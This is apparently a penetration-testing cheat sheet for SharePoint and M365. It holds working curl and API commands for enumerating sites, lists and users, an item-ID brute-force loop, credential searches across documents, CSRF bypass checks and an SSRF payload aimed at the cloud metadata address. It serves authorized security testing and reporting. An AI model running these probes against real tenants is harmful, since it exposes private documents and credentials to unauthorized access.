# SharePoint Security Testing

## Overview

SharePoint (on-premises and Online/M365) is a document collaboration platform with complex permissions, APIs, and integrations. Common findings: broken access control, CSRF, SSRF via web parts, and information disclosure through misconfigured sharing.

## Reconnaissance

### Identify SharePoint Version
```bash
# On-premises: check response headers and version page
curl -I https://<target>/_vti_pvt/info.htm
curl -sk https://<target>/_layouts/15/AboutPage.aspx | grep -i version

# M365: tenant URL patterns
# https://tenant.sharepoint.com
# https://tenant-my.sharepoint.com (OneDrive for Business)

# Graph API version
GET https://graph.microsoft.com/v1.0/sites
```

### Site Discovery
```bash
# Common SharePoint site paths
/_layouts/15/viewlsts.aspx           # Lists all sites
/_api/web/webs                       # API: sub-sites
/_api/search/query?querytext='*'     # Search API

# Common site names to brute
/sites/hr
/sites/finance
/sites/it
/sites/projects
/sites/intranet
/sites/policies
/teams/engineering
```

## SharePoint API Attacks

### Unauthenticated Information Disclosure
```bash
# Check if search is exposed to anonymous users
curl -sk 'https://<target>/_api/search/query?querytext=%22password%22&selectproperties=%22Title,Path,Author%22'

# Anonymous access check
curl -sk 'https://<target>/_api/web/lists' -H 'Accept: application/json;odata=verbose'
```

### REST API Enumeration (Authenticated)
```bash
# Get all lists
GET /_api/web/lists?$select=Title,ItemCount,Hidden

# Get list items (may expose sensitive docs)
GET /_api/web/lists/getbytitle('HR Documents')/items?$select=FileRef,Author,Created

# Get site users
GET /_api/web/siteusers

# Get site groups and members
GET /_api/web/sitegroups?$expand=Users

# Get role assignments
GET /_api/web/roleassignments?$expand=Member,RoleDefinitionBindings
```

### IDOR via List Item Access
```bash
# Enumerate items by ID
for i in {1..100}; do
  curl -sk "https://<target>/_api/web/lists/getbytitle('Contracts')/items($i)" \
    -H "Authorization: Bearer $TOKEN" | jq .
done

# Check for items in deleted state (recycled)
GET /_api/site/RecycleBin?$select=Title,ItemType,DeletedBy,Size
```

## CSRF Testing

SharePoint uses `X-RequestDigest` as CSRF protection:

```bash
# Obtain the Request Digest
POST /_api/contextinfo
# Response: FormDigestValue

# Then submit state-changing request with the token
POST /_api/web/lists/getbytitle('Tasks')/items
X-RequestDigest: <FormDigestValue>
Content-Type: application/json;odata=verbose
{"__metadata":{"type":"SP.Data.TasksListItem"},"Title":"Test"}
```

**Test for CSRF bypass**: Try the POST without `X-RequestDigest` and see if it works.

## SharePoint SSRF via Web Parts

### SOAP Web Service SSRF
```http
POST /_vti_bin/spdisco.aspx HTTP/1.1

# Or via Web Part REST calls that hit internal hosts
GET /_api/SP.WorkManagement.WorkManagementService.GetTasksOfBuckets?bucketId=http://169.254.169.254/latest/meta-data/
```

### Business Connectivity Services (BCS) SSRF
If BCS is configured to external data sources:
```
/_vti_bin/client.svc/ProcessQuery
```

## SharePoint Online (M365) Specific

### External Sharing Misconfiguration
```bash
# Check external sharing level via Graph
GET https://graph.microsoft.com/v1.0/sites/{site-id}/sharing

# Find files shared externally
GET https://graph.microsoft.com/v1.0/sites/{site-id}/drive/root/children?$filter=shared/scope eq 'anonymous'
```

### Anyone Links (Public Links)
Search for files shared via "Anyone with the link":
```bash
GET https://graph.microsoft.com/v1.0/drives/{drive-id}/root/search(q='password')
# Then check sharing details per file
GET https://graph.microsoft.com/v1.0/drives/{drive-id}/items/{item-id}/permissions
```

### SharePoint App-Only Tokens
```bash
# Sites.Read.All + Files.Read.All — overprivileged app access
# Check app registrations with excessive permissions
GET https://graph.microsoft.com/v1.0/applications?$filter=requiredResourceAccess/any(r:r/resourceAppId eq '00000003-0000-0ff1-ce00-000000000000')
```

## Sensitive Data Discovery

### Search for Credentials in SharePoint
```bash
# Via SharePoint Search API
GET /_api/search/query?querytext='password+OR+passwd+OR+secret+OR+credential'&selectproperties='Title,Path,HitHighlightedSummary'

# Common paths to check manually
/sites/IT/SiteAssets/
/sites/HR/Shared Documents/
/_layouts/15/search.aspx
```

### Workflow/PowerAutomate Data
SharePoint workflows may pass credentials to external services via HTTP calls. Check:
```
/sites/{site}/_api/web/lists/getbytitle('Workflow History')/items
```

## Privilege Escalation

### Broken Permissions Inheritance
SharePoint items can break inheritance from parent:
```bash
# Check item-level permissions vs parent
GET /_api/web/lists/getbytitle('Contracts')/items(5)/roleassignments?$expand=Member,RoleDefinitionBindings

# If item has weaker restriction than parent → access item directly
```

### Groups with High Permissions
```bash
# Find groups with Site Collection Admin rights
GET /_api/web/sitegroups?$filter=OnlyAllowMembersViewMembership eq false&$expand=Users
```

## Tools

```bash
# SharePoint recon
o365creeper         # M365 email enumeration
msprobe             # SharePoint endpoint scanning
sparrow             # M365 threat hunting

# API tools
Invoke-SharePointEnum.ps1   # PowerShell enumeration
```

## Reporting Impact

| Finding | Typical Severity |
|---------|-----------------|
| Unauthenticated access to list data | P2 |
| IDOR to other users' documents | P2 |
| CSRF state-change | P3 |
| Credentials in documents | P2–P3 (depends on access) |
| External sharing of sensitive docs | P2–P3 |
| SSRF via web part | P2 |
| Anonymous search returning PII | P2 |
